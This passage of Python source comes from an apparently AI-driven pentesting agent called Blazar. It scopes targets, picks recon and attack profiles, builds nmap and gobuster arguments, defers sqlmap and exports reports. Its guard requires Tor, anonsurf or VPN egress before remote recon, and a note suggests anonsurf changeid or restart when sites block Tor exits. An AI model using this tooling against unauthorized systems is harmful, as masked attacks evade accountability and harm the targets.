    environ: Mapping[str, str] | None = None,
    anonsurf_runner: Callable[[], str] | None = None,
    anonsurf_output: str | None = None,
    vpn_ifaces: Sequence[str] | None = None,
    check_anonsurf: bool = True,
    check_vpn_ifaces: bool = True,
) -> AnonRoutingStatus:
    """Decide whether outbound recon to approved targets may proceed.

    Localhost-only / loopback sessions skip the requirement. ``REQUIRE_ANON=0``
    disables the guard. Default for remote is ``ANON_MODE=block``.
    """
    env = environ if environ is not None else os.environ
    remote = has_remote_approved_target(approved_targets)
    if not remote:
        return AnonRoutingStatus(
            ok=True,
            required=False,
            mode="off",
            signals=(),
            message="Anon routing not required for localhost / loopback-only scope.",
        )
    if not require_anon_env_enabled(env):
        return AnonRoutingStatus(
            ok=True,
            required=False,
            mode="off",
            signals=(),
            message="REQUIRE_ANON=0 — anon routing guard disabled by operator.",
        )
    mode = anon_mode_from_env(approved_targets, environ=env)
    signals = detect_anon_signals(
        environ=env,
        anonsurf_runner=anonsurf_runner,
        anonsurf_output=anonsurf_output,
        vpn_ifaces=vpn_ifaces,
        check_anonsurf=check_anonsurf,
        check_vpn_ifaces=check_vpn_ifaces,
    )
    if signals:
        return AnonRoutingStatus(
            ok=True,
            required=True,
            mode=mode,
            signals=tuple(signals),
            message="Anon routing signals detected: " + ", ".join(signals),
        )
    hint = (
        "No Tor/anonsurf/VPN/proxy signals detected for a live remote target. "
        "Start anonymizing egress first: `sudo anonsurf start` (or enable VPN / "
        "set ALL_PROXY/HTTPS_PROXY), then retry. To bypass intentionally set "
        "REQUIRE_ANON=0 (not recommended for external labs)."
    )
    return AnonRoutingStatus(
        ok=False,
        required=True,
        mode=mode,
        signals=(),
        message=hint,
    )


def ensure_anon_routing(
    approved_targets: Iterable[str],
    *,
    environ: Mapping[str, str] | None = None,
    anonsurf_runner: Callable[[], str] | None = None,
    anonsurf_output: str | None = None,
    vpn_ifaces: Sequence[str] | None = None,
) -> AnonRoutingStatus:
    """Public entry for local_agent: evaluate anon guard before outbound recon."""
    return evaluate_anon_guard(
        approved_targets,
        environ=environ,
        anonsurf_runner=anonsurf_runner,
        anonsurf_output=anonsurf_output,
        vpn_ifaces=vpn_ifaces,
    )


def _maybe_record_tor_edge_acl(
    state: SessionState,
    *,
    evidence_id: str,
    output: str,
    command: str = "",
) -> None:
    """Stamp Tor-edge ACL findings when Google/App Engine 403s under Tor egress."""
    try:
        from egress_remediation import (
            detect_tor_egress,
            looks_like_google_edge_403,
            should_attempt_egress_remediation,
        )
    except Exception:  # noqa: BLE001
        return
    blob = output or ""
    if (
        not looks_like_google_edge_403(blob)
        and "HTTP/2 403" not in blob
        and "HTTP/1.1 403" not in blob
    ):
        return
    tor_active, public_ip = detect_tor_egress()
    host_hint = command or blob
    if not should_attempt_egress_remediation(
        output=blob, url_or_host=host_hint, tor_active=tor_active
    ):
        return
    note = (
        f"Edge ACL HTTP 403 while Tor/anonsurf egress active "
        f"(tor={tor_active} ip={public_ip or 'unknown'}). "
        "Try blazar-egress fix / anonsurf changeid / sudo anonsurf restart "
        "(clearnet gid bypass) / sudo anonsurf stop."
    )
    upsert_finding(state, tag="egress_blocked_tor", source=evidence_id, note=note[:400])
    upsert_finding(state, tag="http_403", source=evidence_id, note=note[:400])
    if "appspot.com" in blob.lower() or "appspot.com" in (command or "").lower():
        upsert_finding(
            state,
            tag="tor_hostile_host",
            source=evidence_id,
            note="App Engine / appspot host often ACLs Tor exits",
        )


def sanitize_report_host(host: str) -> str:
    """Filesystem-safe host fragment for report filenames."""
    text = (host or "target").strip().lower()
    if "://" in text:
        text = urlparse(text).hostname or text
    text = text.strip("[]") or "target"
    cleaned = re.sub(r"[^a-z0-9._-]+", "_", text)
    return cleaned[:80] or "target"


def markdown_card_to_html(body: str, *, title: str = "Blazar report") -> str:
    """Wrap a card body in a dark, sectioned HTML document (METATRON-inspired).

    No MariaDB/SQLite/PDF — markdown/HTML under reports/ only.
    """
    from datetime import datetime as _dt

    safe_title = html.escape((title or "Blazar report").strip() or "Blazar report")
    raw = (body or "").strip()
    # Split on known card headings for section cards.
    heading_re = re.compile(
        r"(?m)^(Confirmed findings|OWASP-mapped|Open routes|How to get in|"
        r"Campaign coverage|Next actions|Observations|Access briefing|"
        r"Likely next gated|Remediations|Evidence refs)\b[^\n]*$"
    )
    parts: list[tuple[str, str]] = []
    matches = list(heading_re.finditer(raw))
    if matches:
        preamble = raw[: matches[0].start()].strip()
        if preamble:
            parts.append(("Overview", preamble))
        for idx, match in enumerate(matches):
            start = match.start()
            end = matches[idx + 1].start() if idx + 1 < len(matches) else len(raw)
            section_title = match.group(0).strip()
            section_body = raw[match.end() : end].strip()
            parts.append((section_title, section_body))
    else:
        parts.append(("Report", raw))

    sections_html: list[str] = []
    for sec_title, sec_body in parts:
        esc_t = html.escape(sec_title)
        esc_b = html.escape(sec_body)
        sections_html.append(
            f'<section class="card">\n'
            f"<h2>{esc_t}</h2>\n"
            f"<pre>{esc_b}</pre>\n"
            f"</section>"
        )
    stamp = _dt.now().strftime("%Y-%m-%d %H:%M:%S")
    return (
        "<!DOCTYPE html>\n<html lang=\"en\">\n<head>\n"
        f"<meta charset=\"utf-8\"/>\n<title>{safe_title}</title>\n"
        "<style>\n"
        "*{box-sizing:border-box;margin:0;padding:0}\n"
        "body{font-family:ui-sans-serif,system-ui,Segoe UI,sans-serif;"
        "background:#0d0d0d;color:#e0e0e0;padding:28px;line-height:1.5}\n"
        ".wrap{max-width:960px;margin:0 auto}\n"
        ".header{border-left:4px solid #c0392b;padding-left:14px;margin-bottom:22px}\n"
        ".header h1{font-size:1.45rem;color:#c0392b;font-weight:700}\n"
        ".header p{color:#888;font-size:.9rem;margin-top:4px}\n"
        ".meta{display:grid;grid-template-columns:1fr 1fr;gap:10px;margin-bottom:22px}\n"
        ".meta div{background:#1a1a1a;border:1px solid #333;border-radius:6px;padding:12px}\n"
        ".meta .label{font-size:.72rem;color:#888;text-transform:uppercase}\n"
        ".meta .value{font-size:1rem;font-weight:600;margin-top:2px}\n"
        "section.card{margin-bottom:18px;background:#111;border:1px solid #2a2a2a;"
        "border-radius:6px;padding:14px 16px}\n"
        "section.card h2{font-size:1rem;color:#c0392b;border-bottom:1px solid #333;"
        "padding-bottom:6px;margin-bottom:10px}\n"
        "pre{white-space:pre-wrap;word-break:break-word;font-family:ui-monospace,"
        "SFMono-Regular,Menlo,Consolas,monospace;font-size:.86rem;color:#ccc}\n"
        ".footer{text-align:center;color:#444;font-size:.75rem;margin-top:28px;"
        "border-top:1px solid #222;padding-top:12px}\n"
        "</style>\n</head>\n<body>\n<div class=\"wrap\">\n"
        f'<div class="header"><h1>Blazar</h1>'
        f"<p>{safe_title}</p></div>\n"
        '<div class="meta">'
        f'<div><div class="label">Generated</div>'
        f'<div class="value">{html.escape(stamp)}</div></div>'
        f'<div><div class="label">Phase</div>'
        f'<div class="value">{html.escape(safe_title)}</div></div>'
        "</div>\n"
        + "\n".join(sections_html)
        + '\n<div class="footer">Generated by Blazar — supervised pentesting agent | '
        "authorized use only. Recon polish inspired by METATRON (MIT).</div>\n"
        "</div>\n</body>\n</html>\n"
    )


def append_session_index(
    *,
    host: str,
    phase: str,
    md_path: Path,
    html_path: Path | None = None,
    reports_dir: Path | None = None,
    when: Any = None,
) -> Path:
    """Append one session export row to reports/index.jsonl (no SQL DB)."""
    from datetime import datetime as _dt

    stamp = (when or _dt.now()).strftime("%Y%m%d_%H%M%S")
    out_dir = Path(reports_dir) if reports_dir is not None else REPORTS_DIR
    out_dir.mkdir(parents=True, exist_ok=True)
    index_path = out_dir / "index.jsonl"
    row = {
        "ts": stamp,
        "host": (host or "").strip(),
        "phase": (phase or "assessment").strip(),
        "md": str(md_path.name),
        "html": str(html_path.name) if html_path is not None else "",
    }
    with index_path.open("a", encoding="utf-8") as handle:
        handle.write(json.dumps(row, ensure_ascii=False) + "\n")
    return index_path


def write_assessment_report(
    body: str,
    *,
    host: str,
    phase: str = "assessment",
    reports_dir: Path | None = None,
    when: Any = None,
) -> Path:
    """Persist an assessment/recon card under reports/ as markdown + HTML + index row."""
    from datetime import datetime as _dt

    stamp = (when or _dt.now()).strftime("%Y%m%d_%H%M%S")
    safe_host = sanitize_report_host(host)
    phase_key = re.sub(r"[^a-z0-9_-]+", "", (phase or "assessment").strip().lower()) or "assessment"
    out_dir = Path(reports_dir) if reports_dir is not None else REPORTS_DIR
    out_dir.mkdir(parents=True, exist_ok=True)
    path = out_dir / f"{phase_key}_{stamp}_{safe_host}.md"
    title = f"{phase_key.replace('_', ' ').title()} — {host}"
    header = (
        f"# {title}\n\n"
        f"_Exported {stamp} by Blazar (reports + HTML index)._\n\n"
    )
    full_body = header + (body or "").strip() + "\n"
    path.write_text(full_body, encoding="utf-8")
    html_path = out_dir / f"{phase_key}_{stamp}_{safe_host}.html"
    html_path.write_text(
        markdown_card_to_html(full_body, title=title),
        encoding="utf-8",
    )
    try:
        append_session_index(
            host=host,
            phase=phase_key,
            md_path=path,
            html_path=html_path,
            reports_dir=out_dir,
            when=when or _dt.now(),
        )
    except OSError:
        pass
    return path


# Scheme words must never become hostnames (avoids gobuster ``-u http://https/``).
_SCHEME_ONLY_HOSTS = frozenset({"http", "https", "ftp", "ftps", "ws", "wss"})


def _heal_double_scheme_url(text: str) -> str:
    """Collapse ``http://https://host`` / ``https://http://host`` to the inner URL."""
    raw = (text or "").strip()
    if not raw:
        return raw
    # Repeat so http://https://http://host still heals.
    for _ in range(3):
        m = re.match(r"(?i)^(https?)://(https?://.+)$", raw)
        if not m:
            break
        raw = m.group(2).strip()
    return raw


def parse_scope_token(value: str) -> dict[str, str]:
    """Parse an approved scope token into host/port/scheme/origin/path fields.

    Supports ``https://host:4280/path``, ``host:6379``, and bare hostnames.
    Heals double-scheme URLs (``http://https://host`` → ``https://host``).
    Rejects scheme-only hosts (``https``, ``http``) so Stage-1 never builds
    ``gobuster -u http://https/``.
    """
    text = _heal_double_scheme_url((value or "").strip())
    empty = {"raw": (value or "").strip(), "host": "", "port": "", "scheme": "", "origin": "", "path": ""}
    if not text:
        return empty
    if "://" in text:
        parsed = urlparse(text)
        host = (parsed.hostname or "").strip().strip("[]")
        try:
            port = str(parsed.port) if parsed.port else ""
        except ValueError:
            # Malformed authority (e.g. host:8080:) — recover digits when present.
            netloc = (parsed.netloc or "").rsplit("@", 1)[-1]
            maybe = netloc.rsplit(":", 1)[-1].strip("[]") if ":" in netloc else ""
            port = maybe if maybe.isdigit() else ""
        scheme = (parsed.scheme or "").strip().lower()
        path = parsed.path or "/"
        if not host or host.lower() in _SCHEME_ONLY_HOSTS:
            return empty
        authority = f"{host}:{port}" if port else host
        origin = f"{scheme}://{authority}" if scheme else ""
        return {
            "raw": (value or "").strip(),
            "host": host,
            "port": port,
            "scheme": scheme,
            "origin": origin,
            "path": path if path.startswith("/") else f"/{path}",
        }
    # Bare host or host:port (IPv6 bracket form left as-is when no port split).
    if text.startswith("[") and "]" in text:
        host = text[1 : text.index("]")].strip()
        rest = text[text.index("]") + 1 :]
        port = rest[1:] if rest.startswith(":") and rest[1:].isdigit() else ""
    elif text.count(":") == 1:
        host, _, maybe_port = text.partition(":")
        host = host.strip()
        port = maybe_port if maybe_port.isdigit() else ""
        if not port:
            host = text.strip()
    else:
        host = text.strip().strip("[]")
        port = ""
    if not host or host.lower() in _SCHEME_ONLY_HOSTS:
        return empty
    return {
        "raw": (value or "").strip(),
        "host": host,
        "port": port,
        "scheme": "",
        "origin": "",
        "path": "/",
    }


def resolve_playbook_web_origin(
    approved: Iterable[str],
    state: SessionState | None = None,
) -> str | None:
    """Absolute web base for Stage-1 ORIGIN placeholders (keeps deep paths).

    Prefers operator URL **including path** when SCOPE names an app root
    (Gruyere instance ``/NNN/``, WebGoat ``/WebGoat/``, …) so headers /
    surface / gobuster hit the lab — not the host marketing/codelab root.
    Bare ``scheme://host[:port]/`` when path is empty or ``/``.
    Never returns scheme-as-host mangling (``http://https/``). Returns
    ``None`` when no plausible web origin exists so callers can skip the
    step instead of emitting a broken gobuster URL.
    """
    # Deep-path SCOPE first (instance / app prefix) — product rule for labs.
    base = primary_web_base_url(approved)
    if base:
        parsed = urlparse(base)
        host = (parsed.hostname or "").strip().strip("[]")
        scheme = (parsed.scheme or "").strip().lower()
        if host and host.lower() not in _SCHEME_ONLY_HOSTS and scheme in {
            "http",
            "https",
        }:
            path = (parsed.path or "").rstrip("/")
            if path:
                return base if base.endswith("/") else (base + "/")
            # Path empty or "/" — normalize to origin root.
            netloc = parsed.netloc or host
            return f"{scheme}://{netloc}/"
    origin = primary_web_origin(approved)
    if origin:
        parsed = urlparse(origin)
        host = (parsed.hostname or "").strip().strip("[]")
        if host and host.lower() not in _SCHEME_ONLY_HOSTS and parsed.scheme:
            return origin.rstrip("/") + "/"
    host = primary_assessment_target(approved)
    if not host or host.lower() in _SCHEME_ONLY_HOSTS:
        return None
    scheme, authority = assessment_http_authority(approved, state)
    auth_host = (authority or host).strip()
    if not auth_host or auth_host.lower() in _SCHEME_ONLY_HOSTS:
        return None
    # Bare authority that is still just a scheme word (paranoia).
    bare = auth_host.split(":", 1)[0].strip().lower()
    if bare in _SCHEME_ONLY_HOSTS:
        return None
    sch = (scheme or "https").strip().lower() or "https"
    if sch not in {"http", "https"}:
        sch = "https"
    return f"{sch}://{auth_host}/"


def primary_assessment_target(approved: Iterable[str]) -> str | None:
    """Prefer a remote approved hostname (no port); otherwise first non-empty host."""
    fallback: str | None = None
    for item in approved:
        parsed = parse_scope_token(str(item))
        name = parsed.get("host") or ""
        if not name:
            continue
        if not is_loopback_host(name):
            return name
        if fallback is None:
            fallback = name
    return fallback


def scope_focus_ports(approved: Iterable[str]) -> set[str]:
    """Ports named in approved URL/host:port tokens (operator focus listeners)."""
    ports: set[str] = set()
    for item in approved:
        port = parse_scope_token(str(item)).get("port") or ""
        if port.isdigit() and 1 <= int(port) <= 65535:
            ports.add(port)
    return ports


def merge_tcp_port_list(*extra_ports: Iterable[str]) -> str:
    """Merge common TCP ports with operator focus ports (stable, unique)."""
    ordered: list[str] = []
    seen: set[str] = set()
    for port in list(_COMMON_TCP_PORT_LIST) + [
        str(p).strip() for group in extra_ports for p in group if str(p).strip()
    ]:
        if not port or port in seen:
            continue
        if not port.isdigit():
            continue
        seen.add(port)
        ordered.append(port)
    return ",".join(ordered) if ordered else _COMMON_TCP_PORTS


def aggressive_tcp_session(state: "SessionState | None") -> bool:
    """True when Stage 2 / campaign flags say use wider TCP (R2)."""
    from blazar_core.session_rails import session_aggressive_tcp

    return session_aggressive_tcp(state)


def _session_rails_deep(state: "SessionState | None") -> bool:
    """CONFIRM ALL / waive / attack_profile=deep via session_rails."""
    from blazar_core.session_rails import session_deep_dig

    return session_deep_dig(state, resolve_attack_profile=resolve_attack_profile)


def clamp_budget(value: int, *, default: int = 8) -> int:
    """Clamp walk/step budgets to N30 caps (4–20)."""
    try:
        n = int(value)
    except (TypeError, ValueError):
        n = int(default)
    return max(_BUDGET_MIN, min(_BUDGET_MAX, n))


def resolve_recon_profile(
    text: str = "",
    *,
    state: "SessionState | None" = None,
    environ: Mapping[str, str] | None = None,
) -> str:
    """N30/N35 recon profile: ``deep`` (default) | ``fast``.

    Phrases: ``quick look`` / ``quick recon`` → fast; ``deep recon`` → deep.
    Env ``BLAZAR_RECON_PROFILE`` overrides session when set. N35: default deep
    (opt out via env/phrase).
    """
    env = environ if environ is not None else os.environ
    lowered = (text or "").lower()
    if any(
        marker in lowered
        for marker in ("deep recon", "full recon", "thorough recon", "deep dig")
    ):
        return "deep"
    if any(
        marker in lowered
        for marker in (
            "quick look",
            "quick recon",
            "fast recon",
            "light recon",
            "shallow recon",
        )
    ):
        return "fast"
    raw = str(env.get("BLAZAR_RECON_PROFILE", "") or "").strip().lower()
    if raw in {"fast", "deep"}:
        return raw
    if state is not None:
        stored = str(getattr(state, "recon_profile", "") or "").strip().lower()
        if stored in {"fast", "deep"}:
            return stored
    return "deep"


def resolve_attack_profile(
    text: str = "",
    *,
    state: "SessionState | None" = None,
    environ: Mapping[str, str] | None = None,
) -> str:
    """N30/N31/N35 attack profile: ``deep`` (default) | ``cheap``.

    Phrases ``try everything`` / ``try it all`` / ``CONFIRM ALL`` / full-campaign
    intent → deep. Opt-out phrases ``cheap attack`` / ``cheap mode`` → cheap.
    N31: active ``confirm_all_remaining`` / ``waive_gated_confirm`` hardens
    mid-walk to deep (cannot fall back to cheap). Env ``BLAZAR_ATTACK_PROFILE``
    when set. N35: default deep.
    """
    env = environ if environ is not None else os.environ
    lowered = (text or "").lower().strip()
    if any(
        marker in lowered
        for marker in (
            "try everything",
            "try it all",
            "confirm all",
            "confirm-all",
            "full campaign",
        )
    ):
        return "deep"
    if text and operator_full_campaign_intent(text):
        return "deep"
    # N31: CONFIRM ALL / waive mid-walk always deep (surface-first dig).
    if state is not None:
        from blazar_core.session_rails import session_confirm_all_active

        if session_confirm_all_active(state):
            return "deep"
    if any(
        marker in lowered
        for marker in (
            "cheap attack",
            "cheap mode",
            "fast attack",
            "light attack",
            "shallow attack",
        )
    ):
        return "cheap"
    raw = str(env.get("BLAZAR_ATTACK_PROFILE", "") or "").strip().lower()
    if raw in {"cheap", "deep"}:
        return raw
    if state is not None:
        stored = str(getattr(state, "attack_profile", "") or "").strip().lower()
        if stored in {"cheap", "deep"}:
            return stored
    return "deep"


def apply_n30_profiles(
    state: "SessionState",
    text: str = "",
    *,
    environ: Mapping[str, str] | None = None,
) -> tuple[str, str]:
    """Resolve and stamp ``recon_profile`` / ``attack_profile`` on the session."""
    recon = resolve_recon_profile(text, state=state, environ=environ)
    attack = resolve_attack_profile(text, state=state, environ=environ)
    state.recon_profile = recon
    state.attack_profile = attack
    return recon, attack


def maybe_spa_matrix_seed(
    state: "SessionState",
    *,
    approved_targets: Iterable[str] | None = None,
    driver: Any | None = None,
    page_factory: Callable[..., Any] | None = None,
) -> dict[str, Any]:
    """N35/N38: under deep recon/attack, Playwright fail-open → N31 force-seed.

    N38 harvests Network API graph + ``next-action`` / Server Action IDs.
    Missing Playwright stamps HUD skip (``browser_fail_open`` / ``n38``) and
    never blocks. Screenshot/cookie/network graph ≠ Access.
    """
    tags = _finding_tags(state)
    if "spa_matrix_seed_done" in tags or "spa_matrix_seed_skip" in tags:
        return {"ok": False, "skipped": True, "reason": "already_done"}
    from blazar_core.session_rails import session_confirm_all_active, session_deep_dig

    deep = session_deep_dig(
        state, resolve_attack_profile=resolve_attack_profile
    ) or resolve_recon_profile(state=state) == "deep" or session_confirm_all_active(
        state
    )
    if not deep:
        return {"ok": False, "skipped": True, "reason": "not_deep"}
    origin = primary_web_origin(approved_targets or ()) or ""
    if not origin:
        return {"ok": False, "skipped": True, "reason": "no_origin"}
    try:
        from blazar_core.browser_session import spa_matrix_seed

        out = spa_matrix_seed(
            state,
            origin,
            approved_targets=list(approved_targets or ()),
            driver=driver,
            page_factory=page_factory,
            upsert_finding_fn=upsert_finding,
        )
        if out.get("fail_open"):
            upsert_finding(
                state,
                tag="spa_matrix_seed_skip",
                source="n38_spa_seed",
                note=(
                    "N38 SPA/Network/Server Action seed skipped — Playwright "
                    "unavailable (fail-open; HUD n38; ≠Access)"
                ),
            )
            try:
                state.n31_last_skip_reason = "spa_playwright_missing"
            except Exception:  # noqa: BLE001
                pass
            try:
                from blazar_core.attribution import stamp_attribution

                stamp_attribution(
                    state,
                    reason="spa_playwright_missing",
                    site="n38_spa_seed",
                )
            except Exception:  # noqa: BLE001 — measurement only
                pass
        else:
            upsert_finding(
                state,
                tag="spa_matrix_seed_done",
                source="n38_spa_seed",
                note=(
                    f"N38 SPA matrix seed cells={out.get('seeded', 0)} "
                    f"routes={len(out.get('spa_routes') or [])} "
                    f"network_apis={len(out.get('network_apis') or [])} "
                    f"server_actions={len(out.get('server_actions') or [])} "
                    "(screenshot/spa_network_graph≠Access)"
                )[:360],
            )
        return out
    except Exception as exc:  # noqa: BLE001 — fail-open
        upsert_finding(
            state,
            tag="spa_matrix_seed_skip",
            source="n38_spa_seed",
            note=f"N38 SPA seed fail-open ({type(exc).__name__}: {exc})",
        )
        return {
            "ok": False,
            "fail_open": True,
            "seeded": 0,
            "access": False,
            "note": str(exc),
        }


def mark_shadow_skip(state: "SessionState", command: str, *, reason: str = "") -> str:
    """N31: false-consume argv (rewrite/reject/defer) without permanent burn.

    Adds to ``shadow_skip_commands`` and temporarily to ``executed_commands`` so
    the walk advances; ``flush_shadow_skips`` restores the vector for other paths.
    """
    key = " ".join((command or "").split())
    if not key:
        return ""
    shadow = list(getattr(state, "shadow_skip_commands", None) or [])
    if key not in {" ".join(c.split()) for c in shadow}:
        shadow.append(key)
        state.shadow_skip_commands = shadow
    executed = list(getattr(state, "executed_commands", None) or [])
    if key not in {" ".join(c.split()) for c in executed}:
        executed.append(key)
        state.executed_commands = executed
    if reason:
        try:
            from blazar_core.coverage_matrix import note_skip_reason

            note_skip_reason(state, reason, site="shadow_skip")
        except Exception:  # noqa: BLE001
            state.n31_last_skip_reason = reason[:80]
            try:
                from blazar_core.attribution import stamp_attribution

                stamp_attribution(state, reason=reason, site="shadow_skip")
            except Exception:  # noqa: BLE001 — measurement only
                pass
    return key


def flush_shadow_skips(state: "SessionState") -> int:
    """Remove shadow-skip keys from ``executed_commands``; clear shadow list."""
    shadow = {" ".join(c.split()) for c in (getattr(state, "shadow_skip_commands", None) or [])}
    if not shadow:
        state.shadow_skip_commands = []
        return 0
    before = len(getattr(state, "executed_commands", None) or [])
    state.executed_commands = [
        c
        for c in (state.executed_commands or [])
        if " ".join(c.split()) not in shadow
    ]
    n = len(shadow)
    state.shadow_skip_commands = []
    return max(0, before - len(state.executed_commands)) or n


def command_truly_executed(state: "SessionState", command: str) -> bool:
    """True when argv was really run — not only shadow-skipped."""
    key = " ".join((command or "").split())
    if not key:
        return False
    shadow = {" ".join(c.split()) for c in (getattr(state, "shadow_skip_commands", None) or [])}
    if key in shadow:
        return False
    return key in {" ".join(c.split()) for c in (state.executed_commands or [])}


def resolve_step_budget(
    cli_steps: int | None = None,
    *,
    environ: Mapping[str, str] | None = None,
    default: int = 20,
) -> int:
    """``BLAZAR_STEP_BUDGET`` env override, else CLI ``--steps``, clamped 4–20."""
    env = environ if environ is not None else os.environ
    raw = str(env.get("BLAZAR_STEP_BUDGET", "") or "").strip()
    if raw.isdigit():
        return clamp_budget(int(raw), default=default)
    if cli_steps is not None:
        return clamp_budget(int(cli_steps), default=default)
    return clamp_budget(default, default=default)


def resolve_walk_budget_override(
    *,
    environ: Mapping[str, str] | None = None,
) -> int | None:
    """Return ``BLAZAR_WALK_BUDGET`` when set (clamped), else None.

    N75: when liberty dial is active, callers may still raise this floor via
    ``apply_walk_liberty`` (env sets a baseline, dial may lift toward 20).
    """
    env = environ if environ is not None else os.environ
    raw = str(env.get("BLAZAR_WALK_BUDGET", "") or "").strip()
    if raw.isdigit():
        return clamp_budget(int(raw), default=8)
    return None


def is_cheap_attack_pad_command(command: str) -> bool:
    """True when argv is Stage-2 pad under cheap attack profile."""
    binary = command_binary(command)
    if not binary:
        return False
    if binary in _CHEAP_ATTACK_PAD_BINARIES:
        return True
    # ZAP full quickurl is pad even if binary resolves oddly.
    lowered = (command or "").lower()
    return "-quickurl" in lowered


def cheap_attack_defers_command(
    state: "SessionState",
    command: str,
    *,
    operator_text: str = "",
    environ: Mapping[str, str] | None = None,
    access_bearing_remaining: bool | None = None,
) -> bool:
    """Under cheap profile, defer pad / unhypothesized sqlmap until Access miss.

    Access miss = no Access-bearing recipes left (``access_bearing_remaining``
    False). Deep profile never defers.
    """
    profile = resolve_attack_profile(
        operator_text, state=state, environ=environ
    )
    if profile != "cheap":
        return False
    binary = command_binary(command)
    tags = {
        str(item.get("tag", "")).lower()
        for item in (getattr(state, "findings", []) or [])
    }
    if binary == "sqlmap":
        if "sqlmap_hypothesis" in tags or "injection_hypothesis" in tags:
            return False
        return True
    if binary in _CHEAP_ATTACK_ACCESS_BINARIES:
        return False
    if not is_cheap_attack_pad_command(command):
        return False
    # Defer pad while Access-bearing work remains (or unknown → defer).
    if access_bearing_remaining is False:
        return False
    return True


def note_rewrite_circuit(
    state: "SessionState",
    *,
    original: str,
    rewritten: str | None,
    threshold: int = REWRITE_CIRCUIT_BREAKER_N,
) -> bool:
    """Track consecutive rewrite→same key; True when breaker should trip.

    Trips when rewritten argv is already in ``executed_commands``, or N
    consecutive rewrites land on the same normalized command key.
    """
    orig_key = " ".join((original or "").split())
    new_key = " ".join((rewritten or "").split()) if rewritten else ""
    if not rewritten or not new_key or new_key == orig_key:
        state.rewrite_streak_key = ""
        state.rewrite_streak_count = 0
        return False
    executed = {" ".join(c.split()) for c in (state.executed_commands or [])}
    if new_key in executed:
        state.rewrite_streak_key = new_key
        state.rewrite_streak_count = max(int(state.rewrite_streak_count or 0), threshold)
        return True
    if new_key == str(state.rewrite_streak_key or ""):
        state.rewrite_streak_count = int(state.rewrite_streak_count or 0) + 1
    else:
        state.rewrite_streak_key = new_key
        state.rewrite_streak_count = 1
    return int(state.rewrite_streak_count or 0) >= max(1, int(threshold))


def reset_rewrite_circuit(state: "SessionState") -> None:
    """Clear rewrite streak after a successful distinct execute."""
    state.rewrite_streak_key = ""
    state.rewrite_streak_count = 0


def nmap_port_argv_fragment(
    state: "SessionState | None" = None,
    *,
    extra_focus: Iterable[str] = (),
    environ: Mapping[str, str] | None = None,
    approved_targets: Iterable[str] | None = None,
) -> str:
    """Nmap port selection fragment: ``-p …``, ``-p-``, or ``--top-ports N``.

    Env ``BLAZAR_NMAP_PORTS``:
      - ``all`` / ``full`` / ``-`` → ``-p-``
      - comma list → ``-p`` that list (+ focus)
      - unset: **deep** recon + campaign host/IP → ``--top-ports 1000``;
        **fast** recon, **web-URL campaigns**, and bare recon → common + focus
        (top-1000 on shared hosts often tarpits; N30 invariant).
    """
    env = environ if environ is not None else os.environ
    raw = str(env.get("BLAZAR_NMAP_PORTS", "")).strip()
    approved = list(approved_targets or [])
    focus = [str(p).strip() for p in extra_focus if str(p).strip().isdigit()]
    if approved:
        focus = list(
            dict.fromkeys(
                focus + [p for p in scope_focus_ports(approved) if str(p).strip().isdigit()]
            )
        )
    if raw.lower() in {"all", "full", "-", "p-", "-p-"}:
        return "-p-"
    if raw:
        parts = [p.strip() for p in raw.replace(" ", ",").split(",") if p.strip().isdigit()]
        return f"-p {merge_tcp_port_list(parts, focus)}"
    recon = resolve_recon_profile(state=state, environ=env)
    if aggressive_tcp_session(state) and recon == "deep":
        # Web-origin campaigns: stay on common+focus — tarpits report thousands of "open".
        if approved and operator_web_only_scope(approved):
            return f"-p {merge_tcp_port_list(focus)}"
        return f"--top-ports {_CAMPAIGN_TOP_PORTS}"
    return f"-p {merge_tcp_port_list(focus)}"


def summarize_open_ports_note(open_ports: Sequence[str]) -> tuple[str, bool]:
    """Return (finding note, is_noise). Caps tarpit scans for cards/Stage 2."""
    ports = [str(p).strip() for p in open_ports if str(p).strip()]
    if not ports:
        return "", False
    if len(ports) <= _OPEN_PORT_NOISE_THRESHOLD:
        return f"open ports: {', '.join(ports)}", False
    high = [
        p
        for p in ports
        if p.split("/", 1)[0] in _HIGH_VALUE_SERVICE_PORTS
    ]
    subset = ", ".join(high[:24]) if high else ", ".join(ports[:12])
    note = (
        f"open ports: {len(ports)} reported (likely tarpit/firewall noise) — "
        f"high-value subset: {subset}"
    )
    return note, True


def _sanitize_nmap_product(product: str) -> str:
    """Drop product strings that look like a glued next port line."""
    text = " ".join((product or "").split())
    if not text:
        return ""
    if re.match(r"^\d+/(?:tcp|udp)\b", text, re.I):
        return ""
    return text[:120]


def apply_nmap_port_fragment(command: str, port_frag: str) -> str:
    """Replace ``-p …`` or ``--top-ports N`` in an nmap example with ``port_frag``."""
    if not command or not port_frag:
        return command
    if re.search(r"(?:-p\s+[\d,-]+|--top-ports\s+\d+)", command):
        return re.sub(
            r"(?:-p\s+[\d,-]+|--top-ports\s+\d+)",
            port_frag,
            command,
            count=1,
        )
    # Insert after timing flags if present.
    if " -Pn " in f" {command} ":
        return command.replace(" -Pn ", f" -Pn {port_frag} ", 1)
    return f"{command} {port_frag}"


def primary_web_origin(approved: Iterable[str]) -> str | None:
    """Return ``scheme://host[:port]`` from the first remote URL-shaped scope token."""
    fallback: str | None = None
    for item in approved:
        parsed = parse_scope_token(str(item))
        origin = parsed.get("origin") or ""
        host = parsed.get("host") or ""
        if not origin or not host:
            continue
        if not is_loopback_host(host):
            return origin
        if fallback is None:
            fallback = origin
    return fallback


def primary_web_base_url(approved: Iterable[str]) -> str | None:
    """First remote http(s) SCOPE URL **including path** (app-rooted attacks).

    Prefer this over ``primary_web_origin`` when building blazar-attack /
    blazar-probe targets so deep-path labs keep their instance prefix.
    """
    fallback: str | None = None
    for item in approved:
        raw = str(item).strip()
        if not raw.lower().startswith(("http://", "https://")):
            continue
        parsed = urlparse(raw)
        host = (parsed.hostname or "").strip().strip("[]")
        if not host:
            continue
        if not is_loopback_host(host):
            return raw
        if fallback is None:
            fallback = raw
    return fallback


def assessment_http_authority(
    approved: Iterable[str],
    state: SessionState | None = None,
) -> tuple[str, str]:
    """Return ``(scheme, host[:port])`` for building web tool URLs.

    Prefers the operator URL origin (preserves ``:4280`` etc.). Falls back to
    hostname + https/http preference from session evidence.
    """
    origin = primary_web_origin(approved)
    if origin:
        parsed = urlparse(origin)
        host = (parsed.hostname or "").strip().strip("[]")
        port = str(parsed.port) if parsed.port else ""
        scheme = (parsed.scheme or "https").lower()
        authority = f"{host}:{port}" if port else host
        return scheme, authority
    host = primary_assessment_target(approved) or ""
    # Only attach a focus port for known/likely web listeners — never Redis/DB/SSH.
    _WEBISH = frozenset(
